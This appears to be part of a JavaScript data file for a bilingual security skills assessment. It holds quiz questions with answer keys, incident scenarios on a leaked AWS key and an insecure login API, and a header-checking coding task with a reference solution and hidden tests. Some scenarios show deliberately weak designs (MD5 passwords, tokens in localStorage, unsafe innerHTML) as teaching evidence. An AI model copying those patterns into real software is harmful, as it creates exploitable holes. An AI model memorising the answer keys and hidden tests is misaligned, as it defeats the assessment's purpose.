      options: { uz: ['SameSite cookie va anti-CSRF token', 'Uzunroq parollar', 'HTTPS ning oʻzi', 'Xato xabarlarini yashirish'], ru: ['SameSite cookie и anti-CSRF токен', 'Более длинные пароли', 'Только HTTPS', 'Скрытие сообщений об ошибках'] },
      why: { uz: 'CSRF brauzer cookie ni avtomatik yuborishidan foydalanadi; SameSite va token buni toʻxtatadi.', ru: 'CSRF использует автоматическую отправку cookie; SameSite и токен это останавливают.' },
      probe: { answer: 1,
        q: { uz: 'Nega CSRF da hujumchi javobni oʻqiy olmaydi, lekin baribir zarar yetkazadi?', ru: 'Почему при CSRF атакующий не может прочитать ответ, но вред всё равно наносит?' },
        options: { uz: ['U javobni ham oʻqiy oladi', 'Same-origin siyosati javobni oʻqishni taqiqlaydi, lekin soʻrovning oʻzi yuboriladi va bajariladi: pul oʻtkazish, email almashtirish kabi harakatlar sodir boʻladi', 'CSRF hech qanday zarar yetkazmaydi', 'Brauzer bunday soʻrovni yubormaydi'], ru: ['Он может прочитать и ответ', 'Same-origin policy запрещает читать ответ, но сам запрос отправляется и выполняется: перевод денег, смена email и т.п. происходят', 'CSRF не наносит никакого вреда', 'Браузер не отправит такой запрос'] },
        why: { uz: 'CSRF - "koʻr" hujum: maqsad maʼlumot olish emas, holatni oʻzgartirish. Shuning uchun GET soʻrovlar hech narsani oʻzgartirmasligi kerak.', ru: 'CSRF - «слепая» атака: цель не получить данные, а изменить состояние. Поэтому GET-запросы ничего не должны менять.' } } },
    { id: 'se-c10', skill: 'hardening', level: 1, answer: 2,
      q: { uz: 'STRIDE dagi "S" nimani bildiradi?', ru: 'Что означает «S» в STRIDE?' },
      options: { uz: ['SQL', 'Session', 'Spoofing - oʻzini boshqa shaxs deb koʻrsatish', 'Scanning'], ru: ['SQL', 'Session', 'Spoofing - выдача себя за другого', 'Scanning'] },
      why: { uz: 'Spoofing ga qarshi - autentifikatsiya.', ru: 'Против spoofing защищает аутентификация.' },
      probe: { answer: 2,
        q: { uz: 'STRIDE dagi har bir tahdidga oʻz himoyasi mos keladi. "Tampering" (oʻzgartirish) ga qarshi qaysi biri?', ru: 'Каждой угрозе STRIDE соответствует своя защита. Что защищает от «Tampering» (изменения)?' },
        options: { uz: ['Autentifikatsiya', 'Rate limiting', 'Butunlik nazorati: raqamli imzo, MAC, yozish huquqlarini cheklash', 'Shifrlangan zaxira nusxalar'], ru: ['Аутентификация', 'Rate limiting', 'Контроль целостности: цифровая подпись, MAC, ограничение прав на запись', 'Зашифрованные резервные копии'] },
        why: { uz: 'Spoofing → autentifikatsiya, Tampering → butunlik, Repudiation → audit loglari, Information disclosure → shifrlash va ruxsatlar, DoS → mavjudlik, Elevation → avtorizatsiya.', ru: 'Spoofing → аутентификация, Tampering → целостность, Repudiation → журналы аудита, Information disclosure → шифрование и доступ, DoS → доступность, Elevation → авторизация.' } } },
    { id: 'se-c11', skill: 'auth', level: 3, answer: 3,
      q: { uz: 'Server JWT ni `jwt.verify(token, publicKey)` bilan tekshiradi va algoritmni token sarlavhasidan oladi. Tokenlar RS256 bilan imzolanadi. Hujumchi sarlavhada algoritmni `HS256` ga almashtirib, tokenni ochiq kalit bilan HMAC qilib imzolasa, nima boʻladi?', ru: 'Сервер проверяет JWT через `jwt.verify(token, publicKey)` и берёт алгоритм из заголовка токена. Токены подписываются RS256. Что будет, если атакующий сменит в заголовке алгоритм на `HS256` и подпишет токен HMAC-ом с публичным ключом?' },
      options: { uz: ['Imzo har doim xato chiqadi', 'Token shifrlangan holga oʻtadi', 'Hech narsa - ochiq kalitni hech kim bilmaydi', 'Kutubxona ochiq kalitni HMAC siri sifatida ishlatib, soxta tokenni qabul qilishi mumkin (algoritm chalkashligi); serverda ruxsat etilgan algoritmni qatʼiy belgilash kerak'], ru: ['Подпись всегда будет неверной', 'Токен станет зашифрованным', 'Ничего - публичный ключ никто не знает', 'Библиотека может использовать публичный ключ как HMAC-секрет и принять поддельный токен (путаница алгоритмов); на сервере нужно жёстко задать разрешённый алгоритм'] },
      why: { uz: 'Ochiq kalit - ochiq, uni hamma biladi. Token qanday tekshirilishini tokenning oʻzi hal qilmasligi kerak.', ru: 'Публичный ключ публичен - его знают все. Токен не должен сам решать, как его проверять.' },
      probe: { answer: 1,
        q: { uz: 'Bu xatoning umumiy saboqi nima?', ru: 'Какой общий урок у этой ошибки?' },
        options: { uz: ['JWT ishlatmaslik kerak', 'Hujumchi nazorat qiladigan maʼlumot (token sarlavhasi) xavfsizlik qarorini belgilamasligi kerak: algoritm, kalit va tekshiruv parametrlari server tomonida qatʼiy', 'Faqat RS512 ishlatish kerak', 'Ochiq kalitni maxfiy saqlash kerak'], ru: ['Не использовать JWT', 'Данные под контролем атакующего (заголовок токена) не должны определять решение безопасности: алгоритм, ключ и параметры проверки жёстко задаёт сервер', 'Использовать только RS512', 'Держать публичный ключ в секрете'] },
        why: { uz: 'Xuddi shu tamoyil `alg: none`, `kid` orqali kalit tanlash va shunga oʻxshash hujumlarga ham tegishli.', ru: 'Тот же принцип касается `alg: none`, выбора ключа через `kid` и похожих атак.' } } },
    { id: 'se-c12', skill: 'crypto', level: 3, answer: 0,
      q: { uz: 'Jamoa maʼlumotni AES-GCM bilan shifrlaydi, lekin har safar bir xil nonce (IV) ishlatadi. Xavf nimada?', ru: 'Команда шифрует данные AES-GCM, но каждый раз использует один и тот же nonce (IV). В чём риск?' },
      options: { uz: ['Bir xil kalit va nonce bilan ikki xabar shifrlansa, ularning XOR i oshkor boʻladi va GCM autentifikatsiyasi ham buziladi - soxta xabar yasash mumkin', 'Hech qanday - kalit maxfiy boʻlsa yetarli', 'Faqat shifrlash sekinlashadi', 'Shifrlangan matn uzunroq boʻlib qoladi'], ru: ['При двух сообщениях с одинаковыми ключом и nonce раскрывается их XOR, и ломается аутентификация GCM - можно подделывать сообщения', 'Никакого - достаточно секретного ключа', 'Только замедлится шифрование', 'Шифртекст станет длиннее'] },
      why: { uz: 'GCM da nonce hech qachon takrorlanmasligi kerak: tasodifiy 96-bit yoki hisoblagich.', ru: 'В GCM nonce никогда не должен повторяться: случайные 96 бит или счётчик.' },
      probe: { answer: 2,
        q: { uz: 'Nega bu yerda "AES - kuchli algoritm" degan dalil yordam bermaydi?', ru: 'Почему здесь не помогает довод «AES - сильный алгоритм»?' },
        options: { uz: ['Chunki AES eskirgan va buzilgan', 'Chunki GCM aslida shifrlash emas', 'Chunki xavfsizlik algoritmning oʻzigagina emas, uni toʻgʻri ishlatishga ham bogʻliq: rejim, nonce, kalit boshqaruvi', 'Chunki 256-bit kalit juda qisqa'], ru: ['Потому что AES устарел и взломан', 'Потому что GCM - это не шифрование', 'Потому что безопасность зависит не только от алгоритма, но и от правильного использования: режим, nonce, управление ключами', 'Потому что 256-битный ключ слишком короткий'] },
        why: { uz: 'Amalda kriptografik xatolarning koʻpi algoritmda emas, ishlatishda boʻladi. Shuning uchun tayyor yuqori darajali kutubxonalar (masalan, libsodium) tavsiya etiladi.', ru: 'Большинство криптографических ошибок на практике - не в алгоритме, а в использовании. Поэтому советуют готовые высокоуровневые библиотеки (например, libsodium).' } } },
    { id: 'se-c13', skill: 'cloud', level: 3, answer: 2,
      q: { uz: 'Prod va test muhiti bitta bulut akkauntida, bir xil IAM foydalanuvchilari bilan. Arxitekturadagi asosiy muammo?', ru: 'Продакшн и тестовая среда в одном облачном аккаунте с одними и теми же IAM-пользователями. Главная проблема архитектуры?' },
      options: { uz: ['Hech qanday - bu tejamkor', 'Faqat hisob-kitob chalkashib ketadi', 'Blast radius: test muhitidagi zaif kod yoki oqib chiqqan kalit prod ga ham yetadi; muhitlarni alohida akkauntlarga ajratish kerak', 'Prod tizimi sekinlashadi'], ru: ['Никакой - это экономно', 'Только запутается биллинг', 'Blast radius: уязвимый код или утёкший ключ в тестовой среде достаёт и до прода; среды нужно разнести по отдельным аккаунтам', 'Прод будет тормозить'] },
      why: { uz: 'Akkaunt - bulutdagi eng kuchli izolyatsiya chegarasi. Test muhitlari esa odatda kuchsizroq himoyalanadi.', ru: 'Аккаунт - самая сильная граница изоляции в облаке. А тестовые среды обычно защищены слабее.' },
      probe: { answer: 1,
        q: { uz: 'Muhitlar ajratilgandan keyin dasturchilarga prod ga kirish qanday beriladi?', ru: 'После разделения сред - как давать разработчикам доступ к проду?' },
        options: { uz: ['Har biriga doimiy admin kaliti', 'Markaziy identifikatsiya (SSO) orqali vaqtinchalik rol, MFA va kirish jurnali bilan; doimiy kalitlarsiz', 'Jamoa chatida umumiy parol', 'Hech qachon kirish bermaslik'], ru: ['Каждому постоянный админ-ключ', 'Через централизованную идентификацию (SSO): временная роль, MFA и журнал доступа; без постоянных ключей', 'Общий пароль в чате команды', 'Никогда не давать доступ'] },
        why: { uz: 'Vaqtinchalik hisob maʼlumotlari oqsa ham tez eskiradi; SSO kirishni bitta joyda oʻchirish imkonini beradi.', ru: 'Временные учётные данные быстро истекают даже при утечке; SSO позволяет отключить доступ в одном месте.' } } },
    { id: 'se-c14', skill: 'web', level: 3, answer: 1,
      q: { uz: 'Parolni tiklash havolasi: `https://app.example/reset?token=...`. Tiklash sahifasida tashqi analitika skripti bor, sahifadagi havolalar esa boshqa saytlarga olib boradi. Qanday xavf bor?', ru: 'Ссылка сброса пароля: `https://app.example/reset?token=...`. На странице сброса стоит внешний скрипт аналитики, а ссылки ведут на другие сайты. Какой риск?' },
      options: { uz: ['Xavf yoʻq, token tasodifiy', 'Token Referer sarlavhasi va analitika orqali uchinchi tomonga oqishi mumkin; `Referrer-Policy: no-referrer`, bir martalik va qisqa muddatli token kerak', 'Faqat sahifa sekin ochiladi', 'Token oqmaydi, chunki HTTPS uni shifrlaydi'], ru: ['Риска нет, токен случайный', 'Токен может утечь третьей стороне через заголовок Referer и аналитику; нужны `Referrer-Policy: no-referrer`, одноразовый и короткоживущий токен', 'Только медленнее грузится страница', 'Токен не утечёт, ведь HTTPS его шифрует'] },
      why: { uz: 'URL dagi sirlar Referer, brauzer tarixi va server loglariga tushadi. HTTPS faqat tarmoqda himoya qiladi.', ru: 'Секреты в URL попадают в Referer, историю браузера и логи серверов. HTTPS защищает только в сети.' },
      probe: { answer: 0,
        q: { uz: 'Tiklash tokeni bazada qanday saqlanishi kerak?', ru: 'Как хранить токен сброса в базе?' },
        options: { uz: ['Xesh sifatida (masalan, SHA-256), muddati va "ishlatildi" belgisi bilan: baza oqsa ham tokenlarni ishlatib boʻlmaydi', 'Ochiq matnda - tekshirish oson', 'Base64 da kodlangan holda', 'Foydalanuvchi paroli bilan bir maydonda'], ru: ['Как хеш (например, SHA-256) со сроком действия и признаком «использован»: даже при утечке базы токены бесполезны', 'Открытым текстом - проще проверять', 'В Base64', 'В одном поле с паролем пользователя'] },
        why: { uz: 'Tiklash tokeni parolga teng: kim uni bilsa, hisobni egallaydi. Uzun tasodifiy token uchun tez xesh yetarli - tanlash baribir imkonsiz.', ru: 'Токен сброса равен паролю: кто его знает, тот захватит учётку. Для длинного случайного токена хватит быстрого хеша - перебор всё равно невозможен.' } } },
    { id: 'se-c15', skill: 'hardening', level: 3, answer: 2,
      q: { uz: 'Zaiflik skaneri 1200 ta topilma berdi; jamoa oyiga 100 tasini tuzata oladi. Ustuvorlikni qanday belgilaysiz?', ru: 'Сканер уязвимостей выдал 1200 находок; команда успевает исправлять 100 в месяц. Как расставите приоритеты?' },
      options: { uz: ['CVSS boʻyicha yuqoridan pastga', 'Alifbo tartibida', 'Avval hozir ekspluatatsiya qilinayotgani maʼlum (masalan, CISA KEV katalogidagi), internetga ochiq va muhim aktivlardagi zaifliklar; keyin qolganlari xavf boʻyicha', 'Avval eng oson tuzatiladiganlar'], ru: ['По CVSS сверху вниз', 'По алфавиту', 'Сначала уязвимости, которые уже эксплуатируются (например, из каталога CISA KEV), на доступных из интернета и важных активах; затем остальные по риску', 'Сначала самые простые в исправлении'] },
      why: { uz: 'Real ekspluatatsiya qilinadigan zaifliklar kam - lekin hodisalarga aynan ular olib keladi. CVSS ning oʻzi kontekstni bilmaydi.', ru: 'Реально эксплуатируемых уязвимостей немного - но именно они ведут к инцидентам. Сам CVSS контекста не знает.' },
      probe: { answer: 1,
        q: { uz: 'Kritik zaiflik uchun yamoq (patch) hali chiqmagan. Nima qilasiz?', ru: 'Для критической уязвимости патча ещё нет. Что делаете?' },
        options: { uz: ['Yamoqni kutamiz, boshqa hech narsa qilib boʻlmaydi', 'Kompensatsiya choralari: xizmatni internetdan yopish yoki cheklash, WAF/IPS qoidasi, funksiyani vaqtincha oʻchirish va ekspluatatsiya belgilarini kuzatish', 'Serverni oʻchirib tashlash', 'Zaiflikni hisobotdan olib tashlash'], ru: ['Ждём патч, больше ничего не сделать', 'Компенсирующие меры: закрыть или ограничить сервис из интернета, правило WAF/IPS, временно отключить функцию и следить за признаками эксплуатации', 'Удалить сервер', 'Убрать уязвимость из отчёта'] },
        why: { uz: 'Yamoq yoʻqligi - harakatsizlik uchun sabab emas. Ochiqlikni kamaytirish ham xavfni kamaytiradi.', ru: 'Нет патча - не повод бездействовать. Снижение доступности тоже снижает риск.' } } },
  ],
  scenarios: [
    {
      id: 'se-s1',
      title: { uz: 'Oqib chiqqan bulut kaliti', ru: 'Утёкший облачный ключ' },
      context: {
        uz: `GitHub secret scanning ogohlantirishi: 2 soat oldin ochiq \`marketing-site\` reposiga commit qilingan:

\`\`\`
# deploy.sh
export AWS_ACCESS_KEY_ID=AKIA...7QX2
export AWS_SECRET_ACCESS_KEY=****************
\`\`\`

Bu kalit \`deploy-bot\` IAM foydalanuvchisiga tegishli va unda \`AdministratorAccess\` siyosati bor.`,
        ru: `Предупреждение GitHub secret scanning: 2 часа назад в публичный репозиторий \`marketing-site\` закоммичено:

\`\`\`
# deploy.sh
export AWS_ACCESS_KEY_ID=AKIA...7QX2
export AWS_SECRET_ACCESS_KEY=****************
\`\`\`

Ключ принадлежит IAM-пользователю \`deploy-bot\` с политикой \`AdministratorAccess\`.`,
      },
      steps: [
        { skill: 'cloud', answer: 1,
          q: { uz: 'Birinchi harakat?', ru: 'Первое действие?' },
          options: { uz: ['Commitni git tarixidan oʻchiraman', 'Kalitni darhol oʻchiraman (deactivate), deploy uchun yangisini beraman', 'Muallifga xat yozaman', 'Repoini private qilaman'], ru: ['Удалю коммит из истории git', 'Сразу деактивирую ключ и выпущу новый для деплоя', 'Напишу автору', 'Сделаю репо приватным'] },
          why: { uz: '2 soat - botlar uchun juda uzoq vaqt. Kalit ishlab turar ekan, xavf davom etadi.', ru: '2 часа - огромный срок для ботов. Пока ключ активен, риск продолжается.' },
          evidence: null },
        { skill: 'cloud', answer: 3,
          q: { uz: 'Kalit oʻchirildi. Endi nimani tekshirasiz?', ru: 'Ключ отключён. Что проверите теперь?' },
          options: { uz: ['Hech narsa - xavf yopildi', 'Faqat repo ruxsatlarini', 'Saytning ishlashini', 'CloudTrail: shu kalit bilan 2 soat ichida qilingan barcha API chaqiruvlar, barcha regionlarda'], ru: ['Ничего - риск закрыт', 'Только права на репо', 'Работу сайта', 'CloudTrail: все API-вызовы этим ключом за 2 часа во всех регионах'] },
          why: { uz: 'Kalit oʻchirilgani hujumchi yaratgan narsalarni oʻchirmaydi.', ru: 'Отключение ключа не удаляет то, что успел создать атакующий.' },
          evidence: {
            uz: `GitHub maʼlumotlari:

\`\`\`
marketing-site   public   forks: 14 (9 tasi commitdan keyin)
secret scanning  AWS Access Key - provayderga xabar berildi
\`\`\``,
            ru: `Данные GitHub:

\`\`\`
marketing-site   public   forks: 14 (9 из них после коммита)
secret scanning  AWS Access Key - провайдер уведомлён
\`\`\``,
          },
          consequence: { uz: 'Kalit faol qoldi: commit oʻchirilgan boʻlsa ham, 9 ta fork da nusxasi bor. Oradan koʻp oʻtmay CloudTrail da notanish IP dan birinchi chaqiruvlar paydo boʻldi.', ru: 'Ключ остался активным: коммит удалён, но копии есть в 9 форках. Вскоре в CloudTrail появились первые вызовы с незнакомого IP.' } },
        { skill: 'cloud', answer: 0,
          q: { uz: 'CloudTrail da boshqa regionda 12 ta yangi katta EC2 instansiya va yangi IAM foydalanuvchi `support-admin` topildi. Nima qilasiz?', ru: 'В CloudTrail: в другом регионе 12 новых больших EC2 и новый IAM-пользователь `support-admin`. Что делаете?' },
          options: { uz: ['Hodisa sifatida eskalatsiya qilaman; instansiyalarni toʻxtataman (dalil uchun snapshot olib), support-admin va uning kalitlarini oʻchiraman, boshqa qolib ketish usullarini qidiraman', 'Instansiyalarni qoldiraman - ular foyda keltirishi mumkin', 'Faqat hisob-kitobni kuzataman', 'Faqat support-admin ni oʻchiraman'], ru: ['Эскалирую как инцидент; остановлю инстансы (сняв снапшоты для улик), удалю support-admin и его ключи, поищу другие способы закрепления', 'Оставлю инстансы - вдруг пригодятся', 'Только буду следить за счётом', 'Удалю только support-admin'] },
          why: { uz: 'Bu - kripto-mayning va qolib ketish (yangi admin). Toʻliq tozalash kerak.', ru: 'Это криптомайнинг и закрепление (новый админ). Нужна полная зачистка.' },
          evidence: {
            uz: `CloudTrail (soʻnggi 2 soat, kalit \`AKIA...7QX2\`):

\`\`\`
10:14  198.51.100.66  sts:GetCallerIdentity             us-east-1
10:15  198.51.100.66  iam:CreateUser support-admin
10:15  198.51.100.66  iam:CreateAccessKey support-admin
10:17  198.51.100.66  ec2:RunInstances ×12 (p3.8xlarge)  ap-south-1
\`\`\``,
            ru: `CloudTrail (последние 2 часа, ключ \`AKIA...7QX2\`):

\`\`\`
10:14  198.51.100.66  sts:GetCallerIdentity             us-east-1
10:15  198.51.100.66  iam:CreateUser support-admin
10:15  198.51.100.66  iam:CreateAccessKey support-admin
10:17  198.51.100.66  ec2:RunInstances ×12 (p3.8xlarge)  ap-south-1
\`\`\``,
          },
          consequence: { uz: 'Siz xavf yopildi deb hisobladingiz. Ertasi kuni hisob-kitob ogohlantirishi keldi: boshqa regionda nimadir soatiga yuzlab dollar sarflayapti.', ru: 'Вы решили, что риск закрыт. На следующий день пришло оповещение биллинга: что-то в другом регионе тратит сотни долларов в час.' } },
        { skill: 'hardening', answer: 2,
          q: { uz: 'Takrorlanmasligi uchun eng muhim oʻzgarish?', ru: 'Самое важное изменение, чтобы не повторилось?' },
          options: { uz: ['Dasturchilarga eslatma yuborish', 'Barcha repolarni private qilish', 'Sirlarni secrets manager ga koʻchirish, CI/pre-commit da secret scanning, deploy-bot huquqini faqat kerakli amallarga cheklash', 'AWS dan voz kechish'], ru: ['Разослать разработчикам напоминание', 'Сделать все репо приватными', 'Перенести секреты в secrets manager, secret scanning в CI/pre-commit, сузить права deploy-bot до нужных действий', 'Отказаться от AWS'] },
          why: { uz: 'Texnik nazorat + eng kam imtiyoz: keyingi oqish boʻlsa ham zarar kichik boʻladi.', ru: 'Технический контроль + минимальные права: даже при следующей утечке ущерб будет мал.' },
          evidence: {
            uz: `Postmortem uchrashuvida dasturchi:

> "Kalitni deploy.sh ga vaqtincha qoʻygandim - CI da sirlarni sozlash qiyin edi."`,
            ru: `На разборе разработчик:

> «Я временно положил ключ в deploy.sh - в CI было сложно настроить секреты».`,
          },
          consequence: { uz: 'Tozalash toʻliq boʻlmadi: `support-admin` kalitlari yoki instansiyalar qolib ketdi. Uch kundan keyin hujumchi shu kalit bilan qaytib, yangi Lambda funksiya yaratdi.', ru: 'Зачистка неполная: остались ключи `support-admin` или инстансы. Через три дня атакующий вернулся с этим ключом и создал новую Lambda-функцию.' } },
      ],
    },
    {
      id: 'se-s2',
      title: { uz: 'Login API ni koʻrib chiqish', ru: 'Ревью API входа' },
      context: {
        uz: `Jamoa yangi login API ni chiqarmoqchi. Dizayndan:

\`\`\`
users.password   = md5(password)
POST /login      → {"token": "<JWT>"}   (frontend uni localStorage ga yozadi)
POST /login      → urinishlar soni cheklanmagan
\`\`\`

Bazada allaqachon 40 000 foydalanuvchi bor.`,
        ru: `Команда хочет выпустить новый API входа. Из дизайна:

\`\`\`
users.password   = md5(password)
POST /login      → {"token": "<JWT>"}   (фронтенд пишет его в localStorage)
POST /login      → число попыток не ограничено
\`\`\`

В базе уже 40 000 пользователей.`,
      },
      steps: [
        { skill: 'crypto', answer: 3,
          q: { uz: 'Parol saqlashdagi muammo?', ru: 'В чём проблема хранения паролей?' },
          options: { uz: ['MD5 juda uzun', 'Muammo yoʻq, xesh qaytarib boʻlmaydi', 'MD5 shifrlash, xesh emas', 'MD5 tez va tuzsiz - oqish boʻlsa parollar tez tiklanadi; bcrypt/Argon2 kerak'], ru: ['MD5 слишком длинный', 'Проблемы нет, хеш необратим', 'MD5 - шифрование, а не хеш', 'MD5 быстрый и без соли - при утечке пароли быстро восстановят; нужен bcrypt/Argon2'] },
          why: { uz: 'Tez xesh + tuz yoʻq = rainbow table va GPU tanlash.', ru: 'Быстрый хеш + нет соли = rainbow tables и перебор на GPU.' },
          evidence: null },
        { skill: 'auth', answer: 1,
          q: { uz: 'Tokenni localStorage da saqlash xavfi?', ru: 'Чем опасно хранить токен в localStorage?' },
          options: { uz: ['Token tezroq eskiradi', 'Har qanday XSS tokenni oʻqib, sessiyani oʻgʻirlaydi; HttpOnly cookie xavfsizroq', 'localStorage hajmi kichik', 'Mobil brauzerlar uni qoʻllamaydi'], ru: ['Токен быстрее устареет', 'Любая XSS прочитает токен и угонит сессию; HttpOnly cookie безопаснее', 'Мало места в localStorage', 'Мобильные браузеры его не поддерживают'] },
          why: { uz: 'localStorage JavaScript uchun toʻliq ochiq.', ru: 'localStorage полностью доступен JavaScript.' },
          evidence: {
            uz: `Frontend kodidan:

\`\`\`js
const { token } = await res.json();
localStorage.setItem('token', token);
// izohlar: el.innerHTML = comment.text
\`\`\``,
            ru: `Из кода фронтенда:

\`\`\`js
const { token } = await res.json();
localStorage.setItem('token', token);
// комментарии: el.innerHTML = comment.text
\`\`\``,
          },
          consequence: { uz: 'Siz MD5 ni qoldirdingiz. Reliz oldidagi xavfsizlik testi bazaning zaxira nusxasidagi 40 000 xeshning 71% ini bir kechada GPU da tikladi.', ru: 'Вы оставили MD5. Тест безопасности перед релизом за одну ночь восстановил на GPU 71% из 40 000 хешей из резервной копии базы.' } },
        { skill: 'auth', answer: 0,
          q: { uz: 'Cheklanmagan login urinishlari qanday hujumga yoʻl ochadi va nima qilish kerak?', ru: 'К какой атаке ведут неограниченные попытки входа и что делать?' },
          options: { uz: ['Brute force va credential stuffing; rate limit, vaqtinchalik bloklash va MFA', 'XSS; CSP qoʻyish', 'SQL injection; parametrlar', 'Hech qanday, parol baribir xeshlangan'], ru: ['Brute force и credential stuffing; rate limit, временная блокировка и MFA', 'XSS; поставить CSP', 'SQL injection; параметры', 'Ни к какой, пароль ведь хеширован'] },
          why: { uz: 'Oqib chiqqan parol bazalari bilan avtomatik kirish - eng keng tarqalgan hujumlardan.', ru: 'Автоматический вход по утёкшим базам паролей - одна из самых частых атак.' },
          evidence: {
            uz: `Staging serveri logi (1 soat):

\`\`\`
POST /login  401  ×18 400   192.0.2.0/24 dan (240 ta IP)
POST /login  200  ×37
\`\`\``,
            ru: `Лог staging-сервера (1 час):

\`\`\`
POST /login  401  ×18 400   из 192.0.2.0/24 (240 IP)
POST /login  200  ×37
\`\`\``,
          },
          consequence: { uz: 'Token localStorage da qoldi. Testda izohlar boʻlimidagi XSS orqali tokenlar begona domenga yuborildi - sessiyalar oʻgʻirlandi.', ru: 'Токен остался в localStorage. На тесте через XSS в комментариях токены отправили на чужой домен - сессии угнаны.' } },
        { skill: 'crypto', answer: 2,
          q: { uz: '40 000 ta mavjud MD5 xeshni foydalanuvchilarni majburan parol almashtirmasdan qanday koʻchirasiz?', ru: 'Как перевести 40 000 существующих MD5-хешей, не заставляя всех менять пароль?' },
          options: { uz: ['Barcha MD5 larni tiklab, bcrypt qilaman', 'Hamma uchun MD5 ni qoldiraman', 'Hozir har birini bcrypt(md5) ga oʻraman, keyingi kirishda toza bcrypt(password) ga qayta xeshlayman', 'Hammaga yangi parol yuboraman'], ru: ['Восстановлю все MD5 и захеширую bcrypt', 'Оставлю MD5 для всех', 'Сейчас оберну каждый в bcrypt(md5), а при следующем входе перехеширую в чистый bcrypt(password)', 'Разошлю всем новые пароли'] },
          why: { uz: 'Oʻrash darhol himoya beradi, qayta xeshlash esa asta-sekin toʻliq migratsiya qiladi.', ru: 'Обёртка защищает сразу, а перехеширование постепенно завершает миграцию.' },
          evidence: {
            uz: `Mahsulot menejeri:

> "40 000 foydalanuvchini parolni almashtirishga majburlasak, yarmi qaytib kelmaydi. Boshqa yoʻl bormi?"`,
            ru: `Продакт-менеджер:

> «Если заставим 40 000 пользователей сменить пароль, половина не вернётся. Есть другой путь?»`,
          },
          consequence: { uz: 'Cheklov qoʻyilmadi: hujum davom etdi va yana 120 ta hisob oqib chiqqan bazalardagi parollar bilan egallandi.', ru: 'Ограничение не поставили: атака продолжилась, и ещё 120 учёток захватили паролями из утёкших баз.' } },
      ],
    },
  ],
  task: {
    slug: 'se-missing-headers',
    entry: 'solve',
    title: { uz: 'Yetishmayotgan sarlavhalar', ru: 'Недостающие заголовки' },
    statement: {
      uz: `\`solve(headers)\` funksiyasini yozing. \`headers\` - HTTP javob sarlavhalari lugʻati (\`dict\`); kalitlarning harf registri har xil boʻlishi mumkin.

Quyidagi roʻyxatdan **yoʻq** sarlavhalarni **aynan shu tartibda va shu yozilishda** qaytaring:

\`Content-Security-Policy\`, \`Strict-Transport-Security\`, \`X-Content-Type-Options\`, \`X-Frame-Options\`.

Qiymati boʻsh satr yoki faqat boʻshliq boʻlgan sarlavha ham yoʻq deb hisoblanadi.`,
      ru: `Напишите функцию \`solve(headers)\`. \`headers\` - словарь (\`dict\`) заголовков HTTP-ответа; регистр ключей может быть любым.

Верните **отсутствующие** заголовки из списка **именно в этом порядке и написании**:

\`Content-Security-Policy\`, \`Strict-Transport-Security\`, \`X-Content-Type-Options\`, \`X-Frame-Options\`.

Заголовок с пустым значением или только пробелами тоже считается отсутствующим.`,
    },
    constraints: { uz: '`0 ≤ len(headers) ≤ 100`; qiymatlar satr.', ru: '`0 ≤ len(headers) ≤ 100`; значения - строки.' },
    starter: 'def solve(headers):\n    pass',
    reference: `def solve(headers):
    required = ['Content-Security-Policy', 'Strict-Transport-Security', 'X-Content-Type-Options', 'X-Frame-Options']
    present = {k.lower() for k, v in headers.items() if str(v).strip()}
    return [h for h in required if h.lower() not in present]`,
    tests: [
      { args: [{ 'Content-Type': 'text/html', 'X-Frame-Options': 'DENY' }], expected: ['Content-Security-Policy', 'Strict-Transport-Security', 'X-Content-Type-Options'], hidden: false },
      { args: [{}], expected: ['Content-Security-Policy', 'Strict-Transport-Security', 'X-Content-Type-Options', 'X-Frame-Options'], hidden: false },
      { args: [{ 'content-security-policy': "default-src 'self'", 'strict-transport-security': 'max-age=31536000', 'x-content-type-options': 'nosniff', 'x-frame-options': 'SAMEORIGIN' }], expected: [], hidden: true },
      { args: [{ 'STRICT-TRANSPORT-SECURITY': 'max-age=63072000', 'X-Content-Type-Options': '   ' }], expected: ['Content-Security-Policy', 'X-Content-Type-Options', 'X-Frame-Options'], hidden: true },
      { args: [{ 'Server': 'nginx', 'Content-Security-Policy': '' }], expected: ['Content-Security-Policy', 'Strict-Transport-Security', 'X-Content-Type-Options', 'X-Frame-Options'], hidden: true },
      { args: [{ 'X-Frame-Options': 'DENY', 'Content-Security-Policy': "frame-ancestors 'none'" }], expected: ['Strict-Transport-Security', 'X-Content-Type-Options'], hidden: true },
    ],
  },
};

/* Round shape shared by every role. Minutes are per round. */
const FORMAT = [
  { kind: 'concepts', minutes: 8, pick: 6 },
  { kind: 'scenario', minutes: 10 },
  { kind: 'coding', minutes: 15 },
];

const ROLES = [SOC, PENTEST, SECENG];

module.exports = { ROLES, SKILLS, FORMAT };
